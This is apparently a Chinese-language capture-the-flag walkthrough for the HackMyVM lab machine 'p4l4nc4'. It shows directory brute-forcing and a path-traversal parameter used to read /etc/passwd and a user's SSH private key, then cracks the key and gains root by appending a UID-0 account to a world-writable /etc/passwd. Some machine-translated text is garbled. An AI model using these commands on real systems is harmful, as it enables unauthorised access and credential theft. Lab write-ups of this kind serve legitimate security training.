---
date: 2025-01-10T00:23:33+08:00
title : 'HackMyVM-p4l4nc4'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sT -sVC -O 192.168.1.186 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey:
|   256 21:a5:80:4d:e9:b6:f0:db:71:4d:30:a0:69:3a:c5:0e (ECDSA)
|_  256 40:90:68:70:66:eb:f2:6c:f4:ca:f5:be:36:82:d0:72 (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.62 (Debian)
MAC Address: 08:00:27:82:8E:E7 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ curl http://192.168.1.186/robots.txt
A palanca-negra-gigante Ã© uma subespÃ©cie de palanca-negra. De todas as subespÃ©cies, esta destaca-se pelo grande tamanho, sendo um dos ungulados africanos mais raros. Esta subespÃ©cie Ã© endÃ©mica de Angola, apenas existindo em dois locais, o Parque Nacional de Cangandala e a Reserva Natural Integral de Luando. Em 2002, apÃ³s a Guerra Civil Angolana, pouco se conhecia sobre a sobrevivÃªncia de mÃºltiplas espÃ©cies em Angola e, de facto, receava-se que a Palanca Negra Gigante tivesse desaparecido. Em janeiro de 2004, um grupo do Centro de Estudos e InvestigaÃ§Ã£o CientÃ­fica da Universidade CatÃ³lica de Angola, liderado pelo Dr. Pedro vaz Pinto, obteve as primeiras evidÃªncias fotogrÃ¡ficas do Ãºnico rebanho que restava no Parque Nacional de Cangandala, ao sul de Malanje, confirmando-se assim a persistÃªncia da populaÃ§Ã£o apÃ³s um duro perÃ­odo de guerra.
Atualmente, a Palanca Negra Gigante Ã© considerada como o sÃ­mbolo nacional de Angola, sendo motivo de orgulho para o povo angolano. Como prova disso, a seleÃ§Ã£o de futebol angolana Ã© denominada de palancas-negras e a companhia aÃ©rea angolana, TAAG, tem este antÃ­lope como sÃ­mbolo. Palanca Ã© tambÃ©m o nome de uma das subdivisÃµes da cidade de Luanda, capital de Angola. Na mitologia africana, assim como outros antÃ­lopes, eles simbolizam vivacidade, velocidade, beleza e nitidez visual
```

巨大的黑杠杆是黑杠杆的一个分支。在所有亚物种中，这一物种以其巨大的体型而闻名，是非洲最稀有的有蹄类动物之一。这个subespa©cie a©enda©mica de Angola，只存在于两个地方，坎甘达拉国家公园和卢安多综合自然保护区。2002年，安哥拉内战结束后，人们对安哥拉许多物种的生存知之甚少，事实上，人们担心巨大的黑杠杆已经消失。中心2004年1月,一组研究和investigaã§的£cientã-大学catã³lica安哥拉博士领导,彼

得去画,从第一批evidãª”fotogrã¡站在剩下º尼克羊群Cangandala国家公园,在安哥拉南部,坚定了这样的persistãª的populaã§的£apã³艰苦年代perã-odo战争。

目前，巨型黑杠杆a©被认为是安哥拉的国家象征，是安哥拉人民的骄傲。为了证明这一点，安哥拉足球队a©被称为palancas-negras和公司aa©rea angolana, TAAG，有这个anta -lope作为他们的标志。Palanca©tamba©m安哥拉首都罗安达市的一个分支的名字。在非洲神话中，就像其他祖先一样，它们象征着活力、速度、美丽和视觉清晰度

```text
$ curl http://192.168.1.186/robots.txt 2>/dev/null | grep -P '\w+' -o| sort| uniq | sed -re 's/a/4/gi' -re 's/e/3/gi' -re 's/i|l/1/gi' > wordlist.txt

$ gobuster dir -u http://192.168.1.186/ -w ./wordlist.txt -x html,php,txt,zip
/n3gr4                (Status: 301) [Size: 314] [--> http://192.168.1.186/n3gr4/]

$ cat wordlist.txt | tr A-Z a-z > wordlist2.txt

$ gobuster dir -u http://192.168.1.186/n3gr4 -w ./wordlist2.txt -x html,php,txt,zip
/m414nj3.php          (Status: 500) [Size: 0]

$ wfuzz -c --hh 0 -w ./wordlists/seclists/Discovery/Web-Content/common.txt -u http://192.168.1.186/n3gr4/m414nj3.php?FUZZ=../../../../etc/passwd
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000003000:   200        22 L     26 W       1066 Ch     "page"

$ curl http://192.168.1.186/n3gr4/m414nj3.php?page=../../../../etc/passwd 2>/dev/null
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
p4l4nc4:x:1000:1000:p4l4nc4,,,:/home/p4l4nc4:/bin/bash

$ curl http://192.168.1.186/n3gr4/m414nj3.php?page=../../../../home/p4l4nc4/.ssh/id_rsa 2>/dev/null
$ ssh2john id_rsa > id_rsa.hash
$ john id_rsa.hash --wordlist=/usr/share/wordlists/rockyou.txt
friendster       (id_rsa)

$ chmod 600 id_rsa; ssh -i id_rsa p4l4nc4@192.168.1.186
p4l4nc4@4ng014:~$ id
uid=1000(p4l4nc4) gid=1000(p4l4nc4) groups=1000(p4l4nc4),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev)

p4l4nc4@4ng014:~$ cat user.txt
HMV{6cfb952777b95ded50a5be3a4ee9417af7e6dcd1}

p4l4nc4@4ng014:~$ ls -la
total 36
drwxr-xr-x 4 p4l4nc4 p4l4nc4 4096 Nov 13 17:50 .
drwxr-xr-x 3 root    root    4096 Nov 13 12:28 ..
-rw------- 1 p4l4nc4 p4l4nc4 3084 Nov 13 17:54 .bash_history
-rw-r--r-- 1 p4l4nc4 p4l4nc4  220 Nov 13 12:28 .bash_logout
-rw-r--r-- 1 p4l4nc4 p4l4nc4 3526 Nov 13 12:28 .bashrc
drwxr-xr-x 3 p4l4nc4 p4l4nc4 4096 Nov 13 13:53 .local
-rw-r--r-- 1 p4l4nc4 p4l4nc4  807 Nov 13 12:28 .profile
drwxr-xr-x 2 p4l4nc4 p4l4nc4 4096 Nov 13 13:41 .ssh
-rw-r--r-- 1 p4l4nc4 p4l4nc4    0 Nov 13 13:00 .sudo_as_admin_successful
-rw-r--r-- 1 p4l4nc4 p4l4nc4   46 Nov 13 17:49 user.txt
```

history 里面有数据

```text
p4l4nc4@4ng014:~$ cat .bash_history

p4l4nc4@4ng014:~$ ls -la /etc/passwd
-rw-rw-rw- 1 root root 1066 Nov 13 12:28 /etc/passwd

$ mkpasswd -m sha512crypt
```

密码：12345

```text
$6$.Oszrt/NQ8V..IXj$hTtPZN/uaHNSItFN7XvaUpP5dvKJTDUC5xaH.2dudLlLS9Q/dqGen1rldC.B2mUTfBqTJxjAa6XoWmwanjnyu/

p4l4nc4@4ng014:~$ echo 'dingtom:$6$.Oszrt/NQ8V..IXj$hTtPZN/uaHNSItFN7XvaUpP5dvKJTDUC5xaH.2dudLlLS9Q/dqGen1rldC.B2mUTfBqTJxjAa6XoWmwanjnyu/:0:0:hacker:/root:/bin/bash' >> /etc/passwd
p4l4nc4@4ng014:~$ su dingtom
Password: 12345
root@4ng014:/home/p4l4nc4# id
uid=0(root) gid=0(root) groups=0(root)

root@4ng014:/home/p4l4nc4# cat /root/root.txt
HMV{4c3b9d0468240fbd4a9148c8559600fe2f9ad727}
```
